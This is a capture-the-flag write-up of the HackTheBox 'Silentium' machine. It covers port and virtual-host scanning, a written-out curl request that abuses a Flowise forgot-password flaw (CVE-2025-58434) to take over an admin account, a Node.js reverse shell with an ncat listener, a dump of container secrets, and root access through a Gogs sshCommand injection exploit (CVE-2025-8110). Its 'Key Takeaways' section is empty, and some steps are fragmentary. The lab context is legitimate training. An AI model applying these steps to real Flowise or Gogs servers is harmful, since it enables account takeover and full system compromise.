# Silentium

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Silentium/Images/sllogo.png" />

## Linux - Easy

- [**User Flag**](https://github.com/kittykrat/HacktheBox/edit/main/Boxes/Silentium/silentium.md#user-flag)
- [**Root Flag**](https://github.com/kittykrat/HacktheBox/edit/main/Boxes/Silentium/silentium.md#root-flag)
- [**Key Takeaways & Lessons Learned**](https://github.com/kittykrat/HacktheBox/edit/main/Boxes/Silentium/silentium.md#key-takeaways--lessons-learned)

## User Flag

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`sudo nmap -sC -sV -p- -T4 --min-rate 1000 -oN nmap_full.txt 10.129.XXX.XXX`

The results from the scan:

<img width="400" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/Silentium/Images/slscan.png" />

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Silentium | Institutional Capital & Lending Solutions
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

***

### Results (Relevant Ports):

| PORT       | STATE           | SERVICE  | VERSION  |
|:-------------:|:-------------:|:-------------:|:-------------:|
| 22/tcp | open | ssh | OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 |
| 80/tcp | open | http | nginx 1.24.0 |

- We then add the target IP to /etc/hosts so that we may access it by hostname:

`echo "10.129.xxx.xxx silentium.htb" | sudo tee -a /etc/hosts`

***

- We look for virtual hosts on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://10.129.XXX.XXX/ \
     -H "Host: FUZZ.silentium.htb" \
     -ac
```

**Results**:

```
staging                 [Status: 200, Size: 3142, Words: 789, Lines: 70, Duration: 115ms]
```

***

- We look for subdomains on our domain using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://silentium.htb/FUZZ \
     -ac
```

```
assets                  [Status: 301, Size: 178, Words: 6, Lines: 8, Duration: 112ms]
```

- We look for subdomains on the virtual host we found using FFuF

```
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt \
     -u http://staging.silentium.htb/FUZZ \
     -ac
```

```
assets                  [Status: 301, Size: 156, Words: 6, Lines: 11, Duration: 108ms]
favicon.ico             [Status: 200, Size: 15406, Words: 99, Lines: 206, Duration: 107ms]
```


***

## Enumeration

- Upon visiting `staging.silentium.htb` we were alerted that it hosted Flowise (AI orchestration platform).

- Flowise Unauthenticated Account Takeover (CVE-2025-58434)

- The /api/v1/account/forgot-password endpoint leaked a password reset token in the response.
- Exploitation:

- ```
  curl -X POST http://staging.silentium.htb/api/v1/account/forgot-password \
  -H "Content-Type: application/json" \
  -H "x-request-from: internal" \
  -d '{"user":{"email":"ben@silentium.htb"}}'
  ```

- The response contained the `tempToken` for the admin user `ben@silentium.htb`.

- Used the token to reset the password:


Logged into Flowise UI as ben@silentium.htb,

used the GUI Custom Tool feature to create a reverse shell:

Created a custom JavaScript tool that executed a Node.js reverse shell.

Attached the tool to a chatflow and triggered it, yielding a reverse shell as node inside a Docker container.


***

> ### CVE-2025-58434
> A critical password reset vulnerability in Flowise, identified as CVE-2025-58434, affects versions 3.0.5 and earlier. This vulnerability allows unauthenticated attackers to take over any account, including administrative accounts, by exploiting a flaw in the forgot-password endpoint.

> ### Log in and retrieve a Bearer token
> With the new password in place we authenticate normally and capture the JWT Bearer token needed for the next stage.


// Start a listener, then fire the exploit
terminal 1 — listener
$ ncat -lvp 4444


// Leak credentials from environment variables
The container environment is loaded with secrets — including SMTP credentials and the Flowise password. We dump everything and spot usable SSH passwords.

```
docker container — root
~ # env
FLOWISE_PASSWORD=REDACTED
HOSTNAME=c78c3cceb7ba
SMTP_PORT=1025
PORT=3000
SENDER_EMAIL=ben@silentium.htb
JWT_ISSUER=ISSUER
JWT_AUTH_TOKEN_SECRET=AABBCCDDAABBCCDDAABBCCDDAABBCCDDAABBCCDD
LLM_PROVIDER=nvidia-nim
FLOWISE_USERNAME=ben
DATABASE_PATH=/root/.flowise
JWT_TOKEN_EXPIRY_IN_MINUTES=360
SMTP_PASSWORD=REDACTED
SMTP_HOST=mailhog
SMTP_USER=test
```

***

## Root Flag


https://github.com/TYehan/CVE-2025-8110-Gogs-RCE-Exploit

 Discovered Gogs (Self‑hosted Git Service) Running as Root
From the host, identified Gogs listening on localhost:3001.

Forwarded the port via SSH:

bash
ssh -L 3001:127.0.0.1:3001 ben@silentium.htb
2. Exploited CVE-2025-8110 (Gogs Authenticated RCE)
Registered a new user on Gogs (open registration enabled).

Generated an API token in Settings → Applications.

Used a public PoC script (CVE-2025-8110-Gogs-RCE-Exploit) to inject a malicious sshCommand into a repository's .git/config.

The command executed a reverse shell to our netcat listener with root privileges.

Captured the root flag at /root/root.txt.

***

## Key Takeaways & Lessons Learned

